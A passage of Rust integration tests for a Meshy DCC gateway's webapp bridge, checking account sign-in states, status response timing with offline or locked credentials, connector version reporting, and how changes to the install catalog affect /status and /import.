    store
        .save(&meshy_dcc_cloud::StoredCredentials {
            refresh_token: None,
            ..credentials("https://api.meshy.ai")
        })
        .unwrap();
    assert_eq!(connected().await, (json!(true), json!("reauth_required")));
    let marker = meshy_dcc_cloud::ReauthMarker {
        reauth_required: true,
        region: Region::Global,
        user_id: Some(USER.to_string()),
        generation: 2,
    };
    std::fs::write(store.auth_path(), serde_json::to_vec(&marker).unwrap()).unwrap();
    assert_eq!(
        connected().await,
        (json!(false), json!("reauth_required")),
        "the sign-in is no longer valid"
    );
    std::fs::write(store.auth_path(), b"{").unwrap();
    assert_eq!(
        connected().await,
        (json!(false), json!("signed_out")),
        "an unreadable file"
    );
}

/// A refresh that fails against Meshy's token endpoint turns
/// `account_state` to `reauth_required` without touching
/// `account_connected`; a refresh that succeeds turns it back.
#[tokio::test]
async fn a_failed_refresh_asks_the_website_for_a_new_sign_in() {
    use axum::Router;
    use axum::http::StatusCode;
    use axum::routing::post;

    let renew = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let answer = renew.clone();
    let meshy = Router::new().route(
        "/openapi/oauth/token",
        post(move || {
            let renew = answer.load(Ordering::SeqCst);
            async move {
                if renew {
                    (
                        StatusCode::OK,
                        axum::Json(json!({
                            "access_token": "access-RENEWED-SECRET",
                            "token_type": "Bearer",
                            "expires_in": 3600
                        })),
                    )
                } else {
                    (
                        StatusCode::SERVICE_UNAVAILABLE,
                        axum::Json(json!({ "message": "try again later" })),
                    )
                }
            }
        }),
    );
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let issuer = format!("http://{}", listener.local_addr().unwrap());
    let server = tokio::spawn(async move {
        let _ = axum::serve(listener, meshy).await;
    });

    let dir = tempfile::tempdir().unwrap();
    let gs = gateway_state(dir.path());
    let creds = tempfile::tempdir().unwrap();
    let account = GatewayAccount::new(AccountConfig {
        token_store_dir: Some(creds.path().to_path_buf()),
        oauth_issuer_override: Some(issuer.clone()),
        mcp_url_override: Some(format!("{issuer}/mcp")),
        disable_env_api_key: true,
        ..AccountConfig::default()
    });
    account.token_store().save(&credentials(&issuer)).unwrap();
    let app = loopback_router(&gs, WebappBridge::new(true).with_account(account.clone()));
    let state = async || {
        let (status, body) = send(&app, Method::GET, "/webapp/v1/status", None).await;
        assert_eq!(status, 200, "{body}");
        assert!(!body.to_string().contains("SECRET"), "{body}");
        (
            body["account_connected"].clone(),
            body["account_state"].clone(),
        )
    };
    assert_eq!(state().await, (json!(true), json!("signed_in")));

    let auth = account.config().auth_manager(Region::Global).unwrap();
    auth.resolve_bearer_token().await.unwrap_err();
    assert_eq!(state().await, (json!(true), json!("reauth_required")));

    renew.store(true, Ordering::SeqCst);
    auth.resolve_bearer_token().await.unwrap();
    assert_eq!(state().await, (json!(true), json!("signed_in")));
    server.abort();
}

/// `ui_url` is the management page the gateway serves, as `meshy-dcc ui`
/// opens it; without one it is left out.
#[tokio::test]
async fn ui_url_names_the_management_page() {
    use meshy_dcc_gateway::build_gateway_router;
    use meshy_dcc_gateway::extension::{
        management_page_url, mount_loopback_extensions_with_management_page,
    };

    let dir = tempfile::tempdir().unwrap();
    let gs = gateway_state(dir.path());
    let url = management_page_url("127.0.0.1:19765".parse().unwrap(), "/admin");
    let app = mount_loopback_extensions_with_management_page(
        build_gateway_router(gs.clone()),
        &gs,
        &[Arc::new(WebappBridge::new(true))],
        Some(url),
    );
    let (status, body) = send(&app, Method::GET, "/webapp/v1/status", None).await;
    assert_eq!(status, 200, "{body}");
    assert_eq!(body["ui_url"], "http://127.0.0.1:19765/admin");

    // Website imports off: still there, the page is how to turn them on.
    let app = mount_loopback_extensions_with_management_page(
        build_gateway_router(gs.clone()),
        &gs,
        &[Arc::new(WebappBridge::new(false))],
        Some("http://127.0.0.1:19765/admin".to_string()),
    );
    let (_, body) = send(&app, Method::GET, "/webapp/v1/status", None).await;
    assert_eq!(body["ui_url"], "http://127.0.0.1:19765/admin");

    let app = loopback_router(&gs, WebappBridge::new(true));
    let (_, body) = send(&app, Method::GET, "/webapp/v1/status", None).await;
    assert!(body.get("ui_url").is_none(), "{body}");
}

/// A loopback port that accepts connections, counts them and never answers.
async fn silent_port() -> (u16, Arc<AtomicUsize>, tokio::task::JoinHandle<()>) {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let accepted = Arc::new(AtomicUsize::new(0));
    let count = accepted.clone();
    let task = tokio::spawn(async move {
        let mut held = Vec::new();
        while let Ok((socket, _)) = listener.accept().await {
            count.fetch_add(1, Ordering::SeqCst);
            held.push(socket);
        }
    });
    (port, accepted, task)
}

/// No network and no locks: `/status` answers within 3 seconds while Meshy
/// cannot be reached, a refresh is due and holds the credential lock, the
/// credential file is locked, and an instance that is starting never answers
/// its readiness probe.
#[tokio::test]
async fn status_answers_in_time_offline_and_with_the_credentials_locked() {
    let dir = tempfile::tempdir().unwrap();
    let gs = gateway_state(dir.path());
    let staging = tempfile::tempdir().unwrap();
    let creds = tempfile::tempdir().unwrap();
    let (meshy_port, meshy_hits, meshy) = silent_port().await;
    let (probe_port, _, probe) = silent_port().await;
    let issuer = format!("http://127.0.0.1:{meshy_port}");
    let account = GatewayAccount::new(AccountConfig {
        token_store_dir: Some(creds.path().to_path_buf()),
        oauth_issuer_override: Some(issuer.clone()),
        mcp_url_override: Some(format!("{issuer}/mcp")),
        disable_env_api_key: true,
        ..AccountConfig::default()
    });
    let store = account.token_store();
    store.save(&credentials(&issuer)).unwrap();
    // Another holder of the refresh lock and, where locks are advisory and
    // a locked file stays readable, of the credential file.
    let _refreshing = store.acquire_refresh_lock().await.unwrap();
    #[cfg(unix)]
    let locked = {
        let file = std::fs::File::open(store.auth_path()).unwrap();
        file.lock().unwrap();
        file
    };

    let mut starting = ServiceEntry::new("blender", "127.0.0.1", probe_port);
    starting.status = ServiceStatus::Booting;
    gs.registry.register(starting).unwrap();
    gs.registry
        .register(live("blender", ID_A, declares(&["glb"], true)))
        .unwrap();
    let host = GatewayImportHost::new(gs.clone()).with_installed_hosts(Arc::new(Vec::new));
    let app = loopback_router(
        &gs,
        WebappBridge::new(true)
            .with_import_service(ImportService::new(
                Arc::new(host),
                offline_fetcher(staging.path()),
            ))
            .with_account(account),
    );

    let started = Instant::now();
    let (status, body) = send(&app, Method::GET, "/webapp/v1/status", None).await;
    let took = started.elapsed();
    assert_eq!(status, 200, "{body}");
    assert!(took < Duration::from_secs(3), "{took:?}");
    assert_eq!(body["account_connected"], true, "{body}");
    assert_eq!(instance_ids(entry_of(&body, "blender").unwrap()), [ID_A]);
    assert_eq!(meshy_hits.load(Ordering::SeqCst), 0, "no request to Meshy");
    #[cfg(unix)]
    locked.unlock().unwrap();
    meshy.abort();
    probe.abort();
}

/// A live instance of `dcc` whose connector registered `version`.
fn live_at(dcc: &str, id: &str, version: &str, capabilities: Option<Value>) -> ServiceEntry {
    let mut entry = live(dcc, id, capabilities);
    entry.adapter_version = Some(version.to_string());
    entry
}

/// A DCC's `adapter_version` is the one its live instances agree on, else
/// the installed one; each instance has its own. One that is not a version
/// is left out.
#[tokio::test]
async fn adapter_version_is_the_connectors() {
    let glb = || declares(&["glb"], false);
    let body = Scenario::on()
        .live(live_at("blender", ID_A, "0.1.6", glb()))
        .live(live_at("blender", ID_B, "0.1.6", glb()))
        .status()
        .await;
    let blender = entry_of(&body, "blender").unwrap();
    assert_eq!(blender["adapter_version"], "0.1.6", "{blender}");
    for instance in blender["instances"].as_array().unwrap() {
        assert_eq!(instance["adapter_version"], "0.1.6", "{instance}");
        assert_eq!(instance["host_version"], "4.5.1", "{instance}");
    }

    let body = Scenario::on()
        .live(live_at("blender", ID_A, "0.1.6", glb()))
        .live(live_at("blender", ID_B, "0.1.5", glb()))
        .installed("blender", false, true)
        .status()
        .await;
    let blender = entry_of(&body, "blender").unwrap();
    assert_eq!(blender["adapter_version"], "0.1.3", "{blender}");
    let versions: Vec<&Value> = blender["instances"]
        .as_array()
        .unwrap()
        .iter()
        .map(|instance| &instance["adapter_version"])
        .collect();
    assert_eq!(versions, [&json!("0.1.6"), &json!("0.1.5")], "{blender}");

    // Not running: the installed connector's.
    let body = Scenario::on().installed("maya", false, true).status().await;
    assert_eq!(entry_of(&body, "maya").unwrap()["adapter_version"], "0.1.3");

    // A connector that needs an upgrade still says which version it is.
    let body = Scenario::on()
        .live(live_at("blender", ID_A, "0.0.9", None))
        .status()
        .await;
    let blender = entry_of(&body, "blender").unwrap();
    assert_eq!(blender["action"], "legacy", "{blender}");
    assert_eq!(blender["adapter_version"], "0.0.9", "{blender}");

    // Not a version.
    let body = Scenario::on()
        .live(live_at("blender", ID_A, "dev build /Users/alice", glb()))
        .status()
        .await;
    let blender = entry_of(&body, "blender").unwrap();
    assert!(blender.get("adapter_version").is_none(), "{blender}");
    assert!(
        blender["instances"][0].get("adapter_version").is_none(),
        "{blender}"
    );
    assert!(!body.to_string().contains("alice"), "{body}");
}

/// `/status` and `/import` follow the catalog installs use, as it changes on
/// disk, and a launchable global install whatever the catalog says.
#[allow(clippy::await_holding_lock)]
#[tokio::test]
async fn the_installation_catalog_in_effect_decides_without_a_restart() {
    const PER_PROJECT: &str =
        "meshy-dcc install --dcc-type unity --project <project-folder> --execute";
    const GLOBAL: &str = "meshy-dcc install --dcc-type unity --execute";
    let root = tempfile::tempdir().unwrap();
    let path = |name: &str| root.path().join(name).to_str().unwrap().to_string();
    let (catalog, cache, data) = (path("catalog.yml"), path("cache.json"), path("data"));
    let env = |catalog: Option<&str>| {
        meshy_dcc_test_utils::EnvVarsGuard::set(&[
            ("MESHY_DCC_CATALOG_PATH", catalog),
            ("MESHY_DCC_INSTALL_CACHE", Some(&cache)),
            ("MESHY_DCC_DATA_DIR", Some(&data)),
        ])
    };
    let publish = |steps: &str| {
        let yaml = format!(
            r#"entries:
  - name: "meshy-dcc-unity"
    description: "Meshy DCC adapter for Unity"
    dcc: ["unity"]
    tags: ["adapter"]
    version: "9.0.0"
    install:
      type: host-package
      url: "https://cdn.meshy.ai/unity.zip"
      sha256: "{}"
      host:
        extract: true
        {steps}
"#,
            "a".repeat(64)
        );
        std::fs::write(&catalog, yaml).unwrap();
    };
    let receipt = |name: &str, project: Option<&str>| {
        let installs = root.path().join("data/installs");
        std::fs::create_dir_all(&installs).unwrap();
        let receipt = json!({
            "dcc_type": "unity", "adapter_version": "9.0.0", "core_version": "0.4.0",
            "installed_at": 1, "project": project,
        });
        std::fs::write(installs.join(name), receipt.to_string()).unwrap();
    };

    let gs = gateway_state(&root.path().join("registry"));
    let service = ImportService::new(
        Arc::new(GatewayImportHost::new(gs.clone())),
        offline_fetcher(&root.path().join("staging")),
    );
    let app = loopback_router(
        &gs,
        WebappBridge::new(true)
            .with_import_service(service)
            .with_account(account_at(&root.path().join("creds"))),
    );
    let conclusion = || async {
        let (_, body) = send(&app, Method::GET, "/webapp/v1/status", None).await;
        let unity = entry_of(&body, "unity").unwrap().clone();
        let (_, error) = send(
            &app,
            Method::POST,
            "/webapp/v1/import",
            Some(&json!({
                "dcc_type": "unity",
                "ticket": "mdt_BwgJCgsMDQ4PEBESExQVFhcYGRobHB0eHyAhIiMkJSY",
            })),
        )
        .await;
        (unity, error)
    };

    let _env = env(Some(&catalog));
    for (steps, command) in [
        (
            r#"project_steps: [["{package_dir}/setup", "{project}"]]"#,
            PER_PROJECT,
        ),
        (r#"steps: [["{package_dir}/setup"]]"#, GLOBAL),
    ] {
        publish(steps);
        let (unity, error) = conclusion().await;
        assert_eq!(unity["reason"], "adapter_not_installed", "{unity}");
        assert_eq!(unity["command"], command, "{unity}");
        assert_eq!(error["code"], "adapter_not_installed", "{error}");
        assert_eq!(error["command"], command, "{error}");
    }

    // Only an install from before the switch: offer the global one.
    receipt("unity-project.json", Some("/project"));
    let (unity, error) = conclusion().await;
    assert_eq!(unity["reason"], "adapter_not_installed", "{unity}");
    assert_eq!(unity["command"], GLOBAL, "{unity}");
    assert_eq!(error["code"], "adapter_not_installed", "{error}");

    receipt("unity.json", None);
    let plans = gs.registry.registry_dir().join("launch-plans");
    std::fs::create_dir_all(&plans).unwrap();
    std::fs::write(
        plans.join("unity.json"),
        json!({"dcc_type": "unity", "executable": catalog, "argv": ["{executable}"]}).to_string(),
    )
    .unwrap();
    let (unity, error) = conclusion().await;
    assert_eq!(unity["action"], "launch", "{unity}");
    assert_eq!(error["can_auto_launch"], true, "{error}");
    drop(_env);

    // No cache, then one that does not verify: the bundled catalog, which
    // installs Unity per project, and the global install still starts.
    let _env = env(None);
    for cached in [None, Some(r#"{"catalog":"{}","attestation":{}}"#)] {
        if let Some(bytes) = cached {
            std::fs::write(&cache, bytes).unwrap();
        }
        let (unity, error) = conclusion().await;
        assert_eq!(unity["action"], "launch", "{unity}");
        assert_eq!(error["can_auto_launch"], true, "{error}");
    }
    std::fs::remove_file(root.path().join("data/installs/unity.json")).unwrap();
    let (unity, error) = conclusion().await;
    assert_eq!(unity["reason"], "project_host_not_running", "{unity}");
    assert_eq!(error["code"], "project_host_not_running", "{error}");
}
